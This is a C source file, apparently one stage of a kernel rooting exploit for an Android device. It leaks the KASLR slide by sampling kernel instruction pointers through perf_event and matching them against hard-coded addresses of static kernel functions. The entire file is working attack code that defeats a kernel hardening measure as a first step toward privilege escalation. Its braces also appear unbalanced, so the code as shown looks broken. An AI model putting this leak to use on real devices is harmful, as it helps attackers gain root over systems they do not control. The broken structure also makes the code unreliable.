/* perf_slide.c — 用 perf SAMPLE_IP 采内核 IP，匹配已知静态函数求 KASLR slide
 * 依据：refs/4.14-GhostLock-Root/src/g4_root_y7s.c 的 [0] 阶段
 * 已知静态地址来自 /tmp/y76fw 的 y76s.elf (nm)
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>

#define HW_PAGES 64

/* 已知静态函数（y76s.elf, PD2156_A_5.22.30） */
static const struct { const char *name; uint64_t addr; uint64_t span; } known[] = {
  { "_raw_spin_trylock",          0xffffff800955cd78ULL, 0x60  },
  { "mm_init",                    0xffffff8008221eb4ULL, 0x200 },
  { "do_futex",                   0xffffff8008321a8cULL, 0x300 },
  { "core_sys_select",            0xffffff8008484fc4ULL, 0x300 },
  { "rt_mutex_adjust_prio_chain", 0xffffff80082c3208ULL, 0x800 },
  { "futex_wait_queue_me",        0xffffff8008327304ULL, 0x300 },
  { "SyS_pselect6",               0xffffff8008485c34ULL, 0x100 },
};
#define NKNOWN ((int)(sizeof(known)/sizeof(known[0])))

static long perf_open(struct perf_event_attr *a) {
    return syscall(__NR_perf_event_open, a, 0, -1, -1, 0);
}

int main(void) {
    struct perf_event_attr a;
    int fd, pgsz;
    void *ring;
    volatile struct perf_event_mmap_page *mp;
    unsigned char *base;
    uint64_t mask, tail = 0;
    static uint64_t ips[4096];
    int nip = 0;
    int i;

    memset(&a, 0, sizeof a);
    a.size = sizeof a;
    a.type = PERF_TYPE_SOFTWARE;
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 5000;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
    a.sample_regs_intr = (1ULL << 31) | (1ULL << 32);
    a.exclude_kernel = 0;
    a.watermark = 1;
    a.wakeup_watermark = 1;

    fd = (int)perf_open(&a);
    if (fd < 0) { printf("SLIDE perf open errno=%d\n", errno); return 1; }
    pgsz = (int)sysconf(_SC_PAGESIZE);
    ring = mmap(NULL, (size_t)(1+HW_PAGES)*pgsz, PROT_READ|PROT_WRITE, MAP_SHARED, fd, 0);
    if (ring == MAP_FAILED) { printf("SLIDE mmap errno=%d\n", errno); return 1; }
    mp = (volatile struct perf_event_mmap_page *)ring;
    base = (unsigned char *)ring + pgsz;
    mask = (uint64_t)(HW_PAGES*pgsz - 1);

    /* 制造内核活动：futex + select（都在内核镜像里） */
    {
        int pf[2]; int fw = 0x1234;
        if (pipe(pf) == 0) {
            for (i = 0; i < 20000 && nip < 3000; i++) {
                uint64_t head;
                struct timeval tv; fd_set ex;
                syscall(SYS_futex, &fw, 0 /*FUTEX_WAIT*/, 0x9999, NULL, NULL, 0); /* 立即返回 */
                if ((i & 7) == 0) {
                    FD_ZERO(&ex); FD_SET(pf[0], &ex);
                    tv.tv_sec = 0; tv.tv_usec = 0;
                    syscall(SYS_select, pf[0]+1, NULL, NULL, &ex, &tv);
                }
                if ((i & 31) != 0) continue;
                __sync_synchronize();
                head = mp->data_head;
        __sync_synchronize();
        while (tail != head) {
            uint64_t off = tail & mask, first;
            unsigned char rec[64];
            struct { uint32_t type; uint16_t misc; uint16_t size; } h;
            uint64_t ip, abi;
            first = (uint64_t)(HW_PAGES*pgsz) - off;
            if (first > sizeof(rec)) first = sizeof(rec);
            memcpy(rec, base + off, first);
            if (first < sizeof(rec)) memcpy(rec + first, base, sizeof(rec) - first);
            memcpy(&h, rec, sizeof h);
            if (h.size < 8 || h.size > sizeof(rec)) break;
            if (h.type == PERF_RECORD_SAMPLE && h.size >= 48) {
                memcpy(&ip,  rec + 8, 8);
                memcpy(&abi, rec + 24, 8);
                if (abi == 2 && ip >= 0xFFFFFF8000000000ULL && nip < 4096)
                    ips[nip++] = ip;
            }
            tail += h.size;
        }
        mp->data_tail = tail;
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    munmap(ring, (1+HW_PAGES)*pgsz);
    close(fd);

    printf("SLIDE ips_collected=%d\n", nip);
    { int q; for (q = 0; q < 10 && q < nip; q++)
        printf("SLIDE   ip[%d]=%#llx\n", q, (unsigned long long)ips[q]); }
    if (!nip) return 2;

    /* 对每个 2MB 对齐的候选 slide，统计命中数 */
    {
        uint64_t best_slide = 0; int best_hits = 0;
        uint64_t s;
        for (s = 0; s < 0x80000000ULL; s += 0x200000ULL) {
            int hits = 0, k;
            for (i = 0; i < nip; i++) {
                for (k = 0; k < NKNOWN; k++) {
                    uint64_t lo = known[k].addr + s;
                    if (ips[i] >= lo && ips[i] < lo + known[k].span) { hits++; break; }
                }
            }
            if (hits > best_hits) { best_hits = hits; best_slide = s; }
        }
        printf("SLIDE best_slide=%#llx hits=%d / %d\n",
               (unsigned long long)best_slide, best_hits, nip);
        if (best_hits > 0) {
            int k;
            printf("SLIDE 校验（每个已知函数的命中数）:\n");
            for (k = 0; k < NKNOWN; k++) {
                int c = 0;
                uint64_t lo = known[k].addr + best_slide;
                for (i = 0; i < nip; i++)
                    if (ips[i] >= lo && ips[i] < lo + known[k].span) c++;
                printf("SLIDE   %-30s hits=%d\n", known[k].name, c);
            }
        }
    }
    return 0;
}
